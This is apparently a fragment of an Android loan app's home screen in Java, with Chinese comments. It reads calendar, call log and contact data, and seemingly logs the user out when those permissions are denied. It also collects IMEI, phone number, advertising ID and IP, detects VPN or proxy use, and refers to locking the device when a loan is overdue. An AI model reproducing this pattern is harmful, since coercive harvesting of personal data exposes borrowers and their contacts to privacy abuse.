            System.out.println("==================xx 从系统界面返回 日历备注");
            if (ContextCompat.checkSelfPermission(getContext(), Manifest.permission.READ_CALENDAR) == PackageManager.PERMISSION_GRANTED) {
                loadCalendarEvents();
            } else {
                outLogin();
            }
        }
        if (requestCode == REQUEST_CALL_CODE) {
            System.out.println("==================xx 从系统界面返回 通话记录");
            if (ContextCompat.checkSelfPermission(getContext(), Manifest.permission.READ_CALL_LOG) == PackageManager.PERMISSION_GRANTED) {
                readCallLogs();
            } else {
                outLogin();
            }
        }
        if (requestCode == REQUEST_SMS_CODE) {
            System.out.println("==================xx 从系统界面返回 短信");
//            if (ContextCompat.checkSelfPermission(getContext(), Manifest.permission.READ_SMS) == PackageManager.PERMISSION_GRANTED) {
//                readSms();
//            } else {
//                outLogin();
//            }
        }
        if (requestCode == READ_CONTACTS_PERMISSION_CODE) {
            System.out.println("==================xx 从系统界面返回 通讯录");
            if (ContextCompat.checkSelfPermission(getContext(), Manifest.permission.READ_CONTACTS) == PackageManager.PERMISSION_GRANTED) {
                getAllContacts();
            } else {
                outLogin();
            }
        }
    }

    // 获取 是否有sim卡 ======================================================================================
    private void getSimInfo() {
        // 检查权限
        if (ContextCompat.checkSelfPermission(getContext(), Manifest.permission.READ_PHONE_STATE)
                != PackageManager.PERMISSION_GRANTED) {
            requestPermissions(new String[]{Manifest.permission.READ_PHONE_STATE}, 100);
            return;
        }

        try {
            // 判断是否有 SIM 卡
            boolean hasSimCard = SimCardHelper.isSimCardReady(getContext());

            // 获取手机号
            String phoneNumber = SimCardHelper.getLine1Number(getContext());
            boolean hasPhoneNumber = phoneNumber != null && !phoneNumber.isEmpty();
//ADID
            System.out.println("===x 是否有SIM卡: " + hasSimCard);
            System.out.println("===x 是否有手机号: " + hasPhoneNumber);
            System.out.println("===x 运营商: " + SimCardHelper.getSimOperatorName(getContext()));

            // 如果需要手机号做风控，可以在这里处理
            if (!hasSimCard) {
                // 没有 SIM 卡的情况
                System.out.println("===x 警告: 设备没有SIM卡");
            }

            if (!hasPhoneNumber) {
                // 没有获取到手机号的情况
                System.out.println("===x 提示: 未能获取到本机号码，请手动输入");
            }

        } catch (Exception e) {
            System.out.println("===x 获取 SIM 信息异常: " + e.getMessage());
            e.printStackTrace();
        }
    }
    // 获取imei
    public static String getImei(Context context) {
        // Android 10+ 无法获取真实IMEI，直接返回空或使用Android ID
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            return getAndroidId(context);  // 降级使用 Android ID
        }

        // Android 9 及以下可以尝试获取
        if (ActivityCompat.checkSelfPermission(context, Manifest.permission.READ_PHONE_STATE)
                != PackageManager.PERMISSION_GRANTED) {
            return "";
        }

        TelephonyManager tm = (TelephonyManager) context.getSystemService(Context.TELEPHONY_SERVICE);
        if (tm == null) return "";

        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                return tm.getImei();  // Android 8-9
            } else {
                return tm.getDeviceId();  // Android 7 及以下
            }
        } catch (SecurityException e) {
            return "";
        }
    }

    public static String getAndroidId(Context context) {
        return Settings.Secure.getString(context.getContentResolver(), Settings.Secure.ANDROID_ID);
    }
    //手机号 ======================================================================================================
    public static String getPhoneNumber(Context context) {
        if (ActivityCompat.checkSelfPermission(context, Manifest.permission.READ_PHONE_STATE)
                != PackageManager.PERMISSION_GRANTED) {
            return "";
        }

        TelephonyManager tm = (TelephonyManager) context.getSystemService(Context.TELEPHONY_SERVICE);
        if (tm == null) return "";

        try {
            // 方法1：直接获取
            String number = tm.getLine1Number();
            if (number != null && !number.isEmpty()) return number;

            // 方法2：通过 SubscriptionManager（双卡）
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                SubscriptionManager sm = (SubscriptionManager) context.getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE);
                if (sm != null) {
                    List<SubscriptionInfo> infos = sm.getActiveSubscriptionInfoList();
                    if (infos != null && !infos.isEmpty()) {
                        String subNumber = infos.get(0).getNumber();
                        if (subNumber != null && !subNumber.isEmpty()) return subNumber;
                    }
                }
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
        return "";
    }
    // 获取本地 IP 地址 ======================================================================================================
    public static String getLocalIpAddress() {
        try {
            Enumeration<NetworkInterface> interfaces = NetworkInterface.getNetworkInterfaces();
            while (interfaces.hasMoreElements()) {
                NetworkInterface iface = interfaces.nextElement();
                Enumeration<InetAddress> addresses = iface.getInetAddresses();
                while (addresses.hasMoreElements()) {
                    InetAddress addr = addresses.nextElement();
                    if (!addr.isLoopbackAddress() && addr.getAddress().length == 4) {
                        return addr.getHostAddress();
                    }
                }
            }
        } catch (SocketException e) {
            e.printStackTrace();
        }
        return "0.0.0.0";
    }
    // 检测是否使用 VPN
    public static boolean isVpnUsed(Context context) {
        ConnectivityManager cm = (ConnectivityManager) context.getSystemService(Context.CONNECTIVITY_SERVICE);
        if (cm == null) return false;

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            Network activeNetwork = cm.getActiveNetwork();
            if (activeNetwork == null) return false;
            NetworkCapabilities caps = cm.getNetworkCapabilities(activeNetwork);
            return caps != null && caps.hasTransport(NetworkCapabilities.TRANSPORT_VPN);
        } else {
            // Android 5-6 降级方案
            try {
                java.lang.reflect.Method m = cm.getClass().getMethod("getActiveNetworkInfo");
                Object info = m.invoke(cm);
                if (info != null) {
                    java.lang.reflect.Field f = info.getClass().getField("isVpn");
                    return (boolean) f.get(info);
                }
            } catch (Exception e) {
                e.printStackTrace();
            }
            return false;
        }
    }

    // 检测是否使用代理
    public static boolean isProxyUsed(Context context) {
        try {
            java.net.Proxy proxy = java.net.ProxySelector.getDefault().select(URI.create("http://www.google.com")).get(0);
            if (proxy.type() == java.net.Proxy.Type.HTTP) {
                return true;
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
        return false;
    }
    // 获取系统应用首次安装时间（可作为参考）
    public static long getSettingsFirstInstallTime(Context context) {
        try {
            PackageInfo info = context.getPackageManager().getPackageInfo("com.android.settings", 0);
            return info.firstInstallTime;
        } catch (PackageManager.NameNotFoundException e) {
            return 0;
        }
    }
    // 在需要获取广告 ID 的地方调用
    private String getAdIdSync() {
        try {
            // 需要在子线程调用，不能在主线程
            AdvertisingIdClient.Info adInfo = AdvertisingIdClient.getAdvertisingIdInfo(getContext());
            return adInfo.getId();
        } catch (Exception e) {
            e.printStackTrace();
            return null;
        }
    }

    //================================================================================================================================================
    //================================================================================================================================================
    //================================================================================================================================================
    @SuppressLint("SetTextI18n")
    private void openPhone() {
        // 创建 Dialog
        dialog = new Dialog(requireActivity());
        dialog.setContentView(R.layout.activity_dialog_phone);

        // 设置窗口属性
        if (dialog.getWindow() != null) {
            dialog.getWindow().setBackgroundDrawable(new ColorDrawable(Color.TRANSPARENT));
            WindowManager.LayoutParams params = dialog.getWindow().getAttributes();
            params.width = dpToPx(320);
            params.height = WindowManager.LayoutParams.WRAP_CONTENT;
            params.gravity = Gravity.CENTER;
            dialog.getWindow().setAttributes(params);
        }

        dialog.setCancelable(false);
        dialog.setCanceledOnTouchOutside(true);

        // 初始化 Helper
        forgotHelper = new DialogPhoneHelper(requireContext(), dialog.getWindow().getDecorView());

        // 设置下一步回调
        forgotHelper.setOnNextListener((code, phone) -> {
            // 验证通过后的逻辑
            setPhone(code, phone);
        });

        // 取消按钮
//        Button btnCancel = dialog.findViewById(R.id.btn_cancel);
//        if (btnCancel != null) {
//            btnCancel.setOnClickListener(v -> {
//                if (forgotHelper != null) {
//                    forgotHelper.destroy();
//                }
//                dialog.dismiss();
//            });
//        }

        dialog.setOnDismissListener(dialogInterface -> {
            if (forgotHelper != null) {
                forgotHelper.destroy();
            }
        });

        dialog.show();
    }

    private void setPhone(String code,String phone) {
        if (phone == null || phone.isEmpty() || code == null || code.isEmpty()) {
            return;
        }
        SetPhoneQo SetPhoneQo = new SetPhoneQo();
        SetPhoneQo.setPhone(phone);
        SetPhoneQo.setCode(code);

        apiService.setPhone(SetPhoneQo).enqueue(new Callback<ResultData<Object>>() {
            @Override
            public void onResponse(Call<ResultData<Object>> call, Response<ResultData<Object>> response) {
                if (Common.isValidReq(response)) {
                    dialog.dismiss();
                    MyToast.showCustom(getContext(), getString(R.string.save_success));
                    getIsEditUserInfo();
                } else {
                    String errorMsg = response.body() != null ? response.body().getMsg() : getContext().getString(R.string.msg_send_failed);
                    MyToast.showCustom(getContext(), errorMsg);
                }
            }
            @Override
            public void onFailure(Call<ResultData<Object>> call, Throwable t) {
                dialog.dismiss();
            }
        });
    }
    private void openEmail() {
        // 创建 Dialog
        dialog = new Dialog(requireActivity());
        dialog.setContentView(R.layout.activity_dialog_email);

        // 设置窗口属性
        if (dialog.getWindow() != null) {
            dialog.getWindow().setBackgroundDrawable(new ColorDrawable(Color.TRANSPARENT));
            WindowManager.LayoutParams params = dialog.getWindow().getAttributes();
            params.width = dpToPx(320);
            params.height = WindowManager.LayoutParams.WRAP_CONTENT;
            params.gravity = Gravity.CENTER;
            dialog.getWindow().setAttributes(params);
        }

        dialog.setCancelable(false);
        dialog.setCanceledOnTouchOutside(true);



        Button btnConfirm = dialog.findViewById(R.id.btn_nextstep);

        btnConfirm.setOnClickListener(view -> {
            String email = ((EditText) dialog.findViewById(R.id.text_input)).getText().toString().trim();
            if (!Validator.isValidEmail(email)) {
                MyToast.showCustom(getContext(), getString(R.string.incorrect_account));
                return;
            }
            setEmail(email);
        });

        dialog.setOnDismissListener(dialogInterface -> {
            if (forgotHelper != null) {
                forgotHelper.destroy();
            }
        });

        dialog.show();
    }

    private void setEmail(String email) {
        if (email == null || email.isEmpty()) {
            return;
        }
        SetEmailQo SetEmailQo = new SetEmailQo();
        SetEmailQo.setEmail(email);

        apiService.setEmail(SetEmailQo).enqueue(new Callback<ResultData<Object>>() {
            @Override
            public void onResponse(Call<ResultData<Object>> call, Response<ResultData<Object>> response) {
                if (Common.isValidReq(response)) {
                    dialog.dismiss();
                    MyToast.showCustom(getContext(), getString(R.string.save_success));
                    getIsEditUserInfo();
                } else {
                    String errorMsg = response.body() != null ? response.body().getMsg() : getContext().getString(R.string.msg_send_failed);
                    MyToast.showCustom(getContext(), errorMsg);
                }
            }
            @Override
            public void onFailure(Call<ResultData<Object>> call, Throwable t) {
                dialog.dismiss();
            }
        });
    }

    /**
     * 同步id
     */
    private void updateRegistrationId() {
        String registrationId = MTCorePrivatesApi.getRegistrationId(getContext());
        if (registrationId != null && !registrationId.isEmpty()) {
            LoginQo loginQo = new LoginQo();
            loginQo.setRegistrationId(registrationId);
            apiService.updateRegistrationId(loginQo).enqueue(new Callback<ResultData<Object>>() {
                @Override
                public void onResponse(Call<ResultData<Object>> call, Response<ResultData<Object>> response) {

                }
                @Override
                public void onFailure(Call<ResultData<Object>> call, Throwable t) {
                }
            });
        }
    }
    /**
     * 加载保存的语言设置
     */
//    private void loadLanguageSetting() {
//        SharedPreferences prefs = requireActivity().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
//        String text = "اردو";
//
//        if (AppConfig.APP_ID == 1000001) {
//            text = "اردو";
//        } else if (AppConfig.APP_ID == 1000002) {
//            text = "English";
//        } else {
//            text = "English";
//        }
//        currentLanguage = prefs.getString(KEY_LANGUAGE, text);
//        binding.zh.setText(currentLanguage);
//    }

    /**
     * 保存语言设置
     */
//    private void saveLanguageSetting(String language) {
//        SharedPreferences prefs = requireActivity().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
//        SharedPreferences.Editor editor = prefs.edit();
//        editor.putString(KEY_LANGUAGE, language);
//        editor.apply();
//    }
    /**
     * 显示语言选择弹窗
     */
//    private void showLanguagePopup(View anchorView) {
//        // 如果已经显示，则关闭
//        if (languagePopup != null && languagePopup.isShowing()) {
//            languagePopup.dismiss();
//            return;
//        }
//
//        // 加载弹窗布局
//        LayoutInflater inflater = LayoutInflater.from(requireContext());
//        View popupView = inflater.inflate(R.layout.layout_popup_language, null);
//
//        // 设置弹窗宽度
//        int popupWidth = 120; // dp
//        float density = getResources().getDisplayMetrics().density;
//        int widthInPx = (int) (popupWidth * density);
//
//        // 创建 PopupWindow
//        languagePopup = new PopupWindow(
//                popupView,
//                widthInPx,
//                ViewGroup.LayoutParams.WRAP_CONTENT,
//                true
//        );
//
//        // 设置背景变暗
//        setBackgroundAlpha(0.5f);
//
//        // 设置点击外部关闭
//        languagePopup.setOutsideTouchable(true);
//        languagePopup.setFocusable(true);
//        languagePopup.setBackgroundDrawable(new ColorDrawable(Color.TRANSPARENT));
//
//        // 设置关闭监听
//        languagePopup.setOnDismissListener(() -> {
//            setBackgroundAlpha(1.0f);
//        });
//
//        // 初始化弹窗内的视图和点击事件
//        initPopupViews(popupView);
//
//        // 获取 anchorView 的位置
//        int[] location = new int[2];
//        anchorView.getLocationOnScreen(location);
//
//        // 计算位置：在 anchorView 下方，右边距20dp
//        int rightMargin = (int) (1 * density); // 20dp 右边距
//        int x = location[0] - widthInPx + anchorView.getWidth() - rightMargin;
//        int y = location[1] + anchorView.getHeight() + 10;
//
//        // 确保不超出屏幕左边
//        if (x < 5) {
//            x = 5; // 左边至少留10dp
//        }
//
//        // 显示在指定位置
//        languagePopup.showAtLocation(anchorView, Gravity.NO_GRAVITY, x, y);
//    }

    public void getUserInfo() {
        apiService.getInfo().enqueue(new Callback<ResultData<GetUserInfoData>>() {
            @Override
            public void onResponse(Call<ResultData<GetUserInfoData>> call, Response<ResultData<GetUserInfoData>> response) {
                if (!isAdded() || getActivity() == null) {
                    return;
                }
                if (Common.isValidReq(response)) {
                    myInfo = response.body().getData();

                    Context context = getContext();
                    if (context != null && myInfo != null) {
                        MTPushPrivatesApi.setAlias(context, 1, myInfo.getId());
                        PrefsUtil.saveUserInfo(context, myInfo);
                    }
                }
            }

            @Override
            public void onFailure(Call<ResultData<GetUserInfoData>> call, Throwable t) {
            }
        });
    }

    /**
     * 初始化弹窗内的视图
     */
//    private void initPopupViews(View popupView) {
//        TextView layoutChinese = popupView.findViewById(R.id.layout_chinese);
//        TextView layoutEnglish = popupView.findViewById(R.id.layout_english);
//        TextView layoutUrdu = popupView.findViewById(R.id.layout_urdu);
//        // 根据当前语言设置选中状态
//        updateLanguageSelection(layoutChinese, layoutEnglish, layoutUrdu);

    // 中文选项点击
//        layoutChinese.setVisibility(View.GONE);
//        if (AppConfig.APP_ID == 1000001) {
//            layoutChinese.setVisibility(View.GONE);
//        } else if (AppConfig.APP_ID == 1000002) {
//            layoutChinese.setVisibility(View.GONE);
//            layoutUrdu.setVisibility(View.GONE);
//        } else {
//            layoutChinese.setVisibility(View.GONE);
//        }
//        layoutChinese.setOnClickListener(v -> {
//            currentLanguage = "中文";
//            System.out.println("xlxlxlxlxl中文" + currentLanguage);
//            binding.zh.setText("中文");
//            updateLanguageSelection(layoutChinese, layoutEnglish, layoutUrdu);
//            languagePopup.dismiss();
//            // 保存语言设置
//            saveLanguageSetting("中文");
//            // 切换语言
//            changeLanguage("zh");
//        });
//
//        // 英文选项点击
//        layoutEnglish.setOnClickListener(v -> {
//            currentLanguage = "English";
//            System.out.println("xlxlxlxlxlEnglish" + currentLanguage);
//            binding.zh.setText("English");
//            updateLanguageSelection(layoutChinese, layoutEnglish, layoutUrdu);
//            languagePopup.dismiss();
//
//            // 保存语言设置
//            saveLanguageSetting("English");
//
//            // 切换语言
//            changeLanguage("en");
//        });
//
//        // 乌尔都语选项点击
//        layoutUrdu.setOnClickListener(v -> {
//            currentLanguage = "اردو";
//            System.out.println("xlxlxlxlxlاردو" + currentLanguage);
//            binding.zh.setText("اردو");
//            updateLanguageSelection(layoutChinese, layoutEnglish, layoutUrdu);
//            languagePopup.dismiss();
//
//            // 保存语言设置
//            saveLanguageSetting("اردو");
//
//            // 切换语言
//            changeLanguage("ur");
//        });
//        System.out.println("xlxlxlxlxl" + currentLanguage);
//    }

    /**
     * 更新语言选中状态（使用红色文字表示选中）
     */
//    private void updateLanguageSelection(TextView chinese, TextView english, TextView urdu) {
//        // 先全部设为未选中
//        chinese.setSelected(false);
//        english.setSelected(false);
//        urdu.setSelected(false);
//
//        // 根据当前语言设置选中
//        if (currentLanguage.equals("中文")) {
//            chinese.setSelected(true);
//        } else if (currentLanguage.equals("English")) {
//            english.setSelected(true);
//        } else if (currentLanguage.equals("اردو")) {
//            urdu.setSelected(true);
//        }
//    }

    /**
     * 设置背景透明度
     */
//    private void setBackgroundAlpha(float alpha) {
//        Window window = requireActivity().getWindow();
//        WindowManager.LayoutParams lp = window.getAttributes();
//        lp.alpha = alpha;
//        window.addFlags(WindowManager.LayoutParams.FLAG_DIM_BEHIND);
//        window.setAttributes(lp);
//    }

    /**
     * 切换应用语言
     */
//    private void changeLanguage(String languageCode) {
//        // 保存语言设置到 SharedPreferences
//        SharedPreferences prefs = requireActivity().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
//
//        String str = "ur";
//
//        if (languageCode.equals("ur")) str = "اردو";
//        if (languageCode.equals("en")) str = "English";
//        if (languageCode.equals("zh")) str = "中文";
//
//        prefs.edit().putString(KEY_LANGUAGE, str).apply();
//
//        AppCompatDelegate.setApplicationLocales(
//                LocaleListCompat.forLanguageTags(languageCode)
//        );
//    }
    public void getRePayMoney() {
        apiService.getRePayMoney().enqueue(new Callback<ResultData<OrderListQo>>() {
            @Override
            public void onResponse(Call<ResultData<OrderListQo>> call, Response<ResultData<OrderListQo>> response) {
                if (Common.isValidReq(response)) {
                    if (response.body().getData() != null) {
                        OrderListQo data = response.body().getData();
                        orderId = data.getId();
                        binding.orderBox.setVisibility(View.VISIBLE);
                        binding.layoutEmpty.setVisibility(View.GONE);
                        binding.repaymentAmount.setText(String.valueOf(data.getAmountDue()));
                        binding.repaymentDate.setText(data.getRepayTime());
                        binding.layoutData.setVisibility(View.VISIBLE);

                        if (data.getStatus() == 7) {
                            binding.repaymentAmount.setTextColor(0xFFB40134);
                            binding.repaymentCuerrny.setTextColor(0xFFB40134);
                            binding.repaymentCuerrny.setText(AppConfig.CURRENCY_CODE);
                            binding.repaymentDate.setText(getString(R.string.overdue_text));
                            binding.repaymentDate.setTextColor(0xFFB40134);
                            binding.repaymentDatetext.setVisibility(View.GONE);
                        }
                    } else {
                        orderId = null;
                        binding.orderBox.setVisibility(View.GONE);
                        binding.layoutEmpty.setVisibility(View.VISIBLE);
                        binding.layoutData.setVisibility(View.GONE);
                    }
                }
            }

            @Override
            public void onFailure(Call<ResultData<OrderListQo>> call, Throwable t) {
                System.out.println(getString(R.string.network_request_failed));
            }
        });
    }

    private void goLoanInfo() {
        if (orderId != null) {
            Intent intent = new Intent(getContext(), BillDetails.class);
            intent.putExtra("order_no", String.valueOf(orderId));
            startActivity(intent);
        }
    }
    public void getUserMoney() {
        String phoneModel = SkyTechDeviceLockManager.getDeviceModelPublic();
        apiService.userMoney(AppConfig.APP_ID,phoneModel).enqueue(new Callback<ResultData<UserMoneyData>>() {
            @Override
            public void onResponse(Call<ResultData<UserMoneyData>> call, Response<ResultData<UserMoneyData>> response) {
                if (Common.isValidReq(response)) {
                    System.out.println("=====金额状态展示" + String.valueOf(response.body().getData().getLimitAmount()));
                    if (response.body().getData().getLimitAmount() == 200000) {
                        binding.tvQuotaMoneyMr.setVisibility(View.VISIBLE);
                        binding.tvQuotaMoney.setVisibility(View.GONE);
                        binding.tvQuotaMoneyMr.setText("10,000-600,000");
                    } else {
                        binding.tvQuotaMoney.setVisibility(View.VISIBLE);
                        binding.tvQuotaMoneyMr.setVisibility(View.GONE);
                        binding.tvQuotaMoney.setText(String.valueOf(response.body().getData().getLimitAmount()));
                    }
//                    binding.overdueLock.setText(getString(R.string.overdue_lock_warning, response.body().getData().getLockInFee()));
                    status = response.body().getData().getStatus();
                    if (status == 0) {
                        binding.identity.setText(R.string.not_open); // 未开放
                        binding.identity.setTextColor(0XFF016839);
                        binding.identity.setBackgroundResource(R.drawable.ic_home_nobtn);
                    } else if (status == 2) {
                        binding.identity.setText(R.string.loan_in_progress); // 贷款中
                        binding.identity.setTextColor(0XFF016839);
                        binding.identity.setBackgroundResource(R.drawable.ic_home_nobtn);
                    } else if (status == 3) {
                        if (response.body().getData().getIsResubmit() == 1) {
                            binding.identity.setText(R.string.please_resubmit); // 放款中
                            binding.identity.setTextColor(0XFFB40134);
                            binding.identity.setBackgroundResource(R.drawable.ic_home_nobtnno);
                        } else {
                            binding.identity.setText(R.string.loan_status_lending); // q
                            binding.identity.setTextColor(0XFF016839);
                            binding.identity.setBackgroundResource(R.drawable.ic_home_nobtn);
                        }
                    } else {
                        binding.identity.setText(R.string.apply_loan); // 申请贷款
                        binding.identity.setTextColor(0XFFFFFFFF);
                        binding.identity.setBackgroundResource(R.drawable.detailsbutton);
                    }
                    binding.identity.setVisibility(View.VISIBLE);
                }
            }

            @Override
            public void onFailure(Call<ResultData<UserMoneyData>> call, Throwable t) {
                if (!isAdded() || getActivity() == null) {
                    System.out.println("=== Fragment 已分离，跳过处理");
                    return;
                }
                System.out.println(getString(R.string.network_request_failed));
            }
        });
        if (binding != null && binding.tvQuotaMoney.getText().toString().trim().isEmpty()) {
            binding.tvQuotaMoney.setText("");
            binding.tvQuotaMoneyMr.setText("");
        }
    }
    private void reportDeviceInfo() {
        // 获取设备标识（AndroidID）
        String androidId = Settings.Secure.getString(
                requireContext().getContentResolver(),
                Settings.Secure.ANDROID_ID);

        // 获取 UserAgent
        String userAgent = System.getProperty("http.agent");

        // 获取 IP（需要调用一个 IP 查询接口）
        // 或者后端从请求头获取

        // 上报给后端
        String url = "https://你的后端/api/matchFbclid";

        System.out.println("=====androidId" + androidId + "||" + userAgent);
        NetworkHelper.getPublicIp(ip -> {
            System.out.println("=====androidId" + ip);
        });
//        JSONObject body = new JSONObject();
//        body.put("androidId", androidId);
//        body.put("userAgent", userAgent);
        // IP 由后端从请求头获取

        // 发送请求...
    }

    public void getIsEditUserInfo() {
        token = PrefsUtil.getToken(requireContext());

        if (token == null || token.isEmpty()) {
            Intent intent = new Intent(requireActivity(), LoginActivity.class);
            startActivity(intent);
            return;
        }
        String phoneModel = SkyTechDeviceLockManager.getDeviceModelPublic();
        apiService.getIsEditUserInfo(phoneModel).enqueue(new Callback<ResultData<GetIsEditUserInfoData>>() {
            @Override
            public void onResponse(Call<ResultData<GetIsEditUserInfoData>> call, Response<ResultData<GetIsEditUserInfoData>> response) {
                if (Common.isValidReq(response)) {
                    if (response.body().getData().getStatus() == 3) return;
                    if (response.body().getData().getStatus() == 4) {
                        showUnfollowDialog();
                        return;
                    }
                    if (response.body().getData().getStatus() == 2) {
                        Intent intent = new Intent(requireActivity(), NumberLoans.class);
                        startActivity(intent);
                    } else {
                        Intent intent = new Intent(requireActivity(), Information.class);
                        startActivity(intent);
                    }
                } else {
                    MyToast.showCustom(getContext(), response.body().getMsg());
                }
            }

            @Override
            public void onFailure(Call<ResultData<GetIsEditUserInfoData>> call, Throwable t) {
                if (!isAdded() || getActivity() == null) {
                    return;
                }
                MyToast.showCustom(getContext(), getString(R.string.network_timeout));
            }
        });
    }
    private void showUnfollowDialog() {
        Dialog dialog = new Dialog(getContext());
        dialog.setContentView(R.layout.activity_dialog_unfollow);
        TextView textView = dialog.findViewById(R.id.text);
        textView.setText((R.string.qualification_not_met));

        // 设置窗口属性
        if (dialog.getWindow() != null) {
            // 关键：设置背景透明
            dialog.getWindow().setBackgroundDrawable(new ColorDrawable(Color.TRANSPARENT));
            // 设置宽度
            WindowManager.LayoutParams params = dialog.getWindow().getAttributes();
            params.width = dpToPx(260);  // 固定宽度 300dp
            params.height = WindowManager.LayoutParams.WRAP_CONTENT;
            params.gravity = Gravity.CENTER;
            dialog.getWindow().setAttributes(params);
        }

        // 设置按钮点击事件
        Button btnCancel = dialog.findViewById(R.id.btn_cancel);
        Button btnConfirm = dialog.findViewById(R.id.btn_confirm);

        btnCancel.setOnClickListener(v -> dialog.dismiss());

        btnConfirm.setOnClickListener(v -> {
            dialog.dismiss();
        });

        dialog.show();
    }
    /**
     * dp 转 px
     */
    private int dpToPx(int dp) {
        float density = getResources().getDisplayMetrics().density;
        return (int) (dp * density);
    }

    @androidx.annotation.Nullable
    @Override
    public Animation onCreateAnimation(int transit, boolean enter, int nextAnim) {
        return super.onCreateAnimation(transit, enter, nextAnim);
    }

    @androidx.annotation.Nullable
    @Override
    public Animator onCreateAnimator(int transit, boolean enter, int nextAnim) {
        return super.onCreateAnimator(transit, enter, nextAnim);
    }
}